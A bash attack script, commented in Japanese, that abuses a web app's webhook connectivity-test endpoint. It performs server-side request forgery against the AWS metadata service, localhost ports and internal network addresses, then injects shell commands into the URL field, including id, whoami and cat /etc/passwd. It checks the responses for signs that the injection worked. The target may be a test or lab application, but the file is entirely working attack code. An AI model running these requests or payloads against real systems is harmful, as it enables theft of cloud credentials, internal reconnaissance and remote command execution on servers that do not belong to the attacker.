#!/bin/bash
# SSRF + OSコマンドインジェクション
# Webhook疎通確認機能を悪用

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== SSRF + CMDi ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# チャットグループ ID を取得
log "チャットグループを取得..."
CHAT=$(get "/chat")
GROUP_ID=$(echo "$CHAT" | grep -oP '/chat/groups/\K\d+' | head -1)
if [ -z "$GROUP_ID" ]; then
    warn "チャットグループが見つからない。グループを作成..."
    CSRF=$(get_csrf "/chat/groups/create")
    curl -s -o /dev/null \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/chat/groups" \
        -d "_token=${CSRF}&name=テストグループ"
    CHAT=$(get "/chat")
    GROUP_ID=$(echo "$CHAT" | grep -oP '/chat/groups/\K\d+' | head -1)
fi
ok "グループ ID: $GROUP_ID"
sleep_delay

webhook_test() {
    local url="$1"
    curl -s \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/chat/groups/$GROUP_ID/webhook-test" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"$url\"}"
}

# SSRF: 内部ネットワークスキャン
log "--- SSRF ---"

log "SSRF: AWS メタデータサービスへのアクセス試行..."
RESP=$(webhook_test "http://169.254.169.254/latest/meta-data/")
ok "メタデータサービス応答: $RESP"
sleep_delay

log "SSRF: localhost のポートスキャン..."
for PORT in 22 80 3306 6379 8080 9200; do
    RESP=$(webhook_test "http://localhost:$PORT")
    ok "localhost:$PORT → $RESP"
    sleep 0.3
done
sleep_delay

log "SSRF: 内部ネットワーク探索..."
for IP in "10.0.0.1" "172.17.0.1" "192.168.1.1"; do
    RESP=$(webhook_test "http://$IP/")
    ok "$IP → $RESP"
    sleep 0.3
done
sleep_delay

# CMDi: コマンドインジェクション
log "--- CMDi ---"

log "CMDi: セミコロンによるコマンド区切り..."
RESP=$(webhook_test "http://example.com; id")
ok "'; id' 応答: $RESP"
if echo "$RESP" | grep -qi "uid="; then
    ok "!!! コマンド実行成功: id コマンドの出力を確認 !!!"
fi
sleep_delay

log "CMDi: バックティックによるコマンド実行..."
RESP=$(webhook_test 'http://example.com `id`')
ok "バックティック応答: $RESP"
sleep_delay

log "CMDi: $(id) 形式..."
RESP=$(webhook_test 'http://example.com $(whoami)')
ok '$(whoami) 応答: '"$RESP"
sleep_delay

log "CMDi: パイプによるコマンド実行..."
RESP=$(webhook_test "http://example.com | cat /etc/passwd")
ok "パイプ応答: $RESP"
if echo "$RESP" | grep -qi "root:"; then
    ok "!!! /etc/passwd の内容を取得 !!!"
fi

log "SSRF/CMDi 攻撃完了"
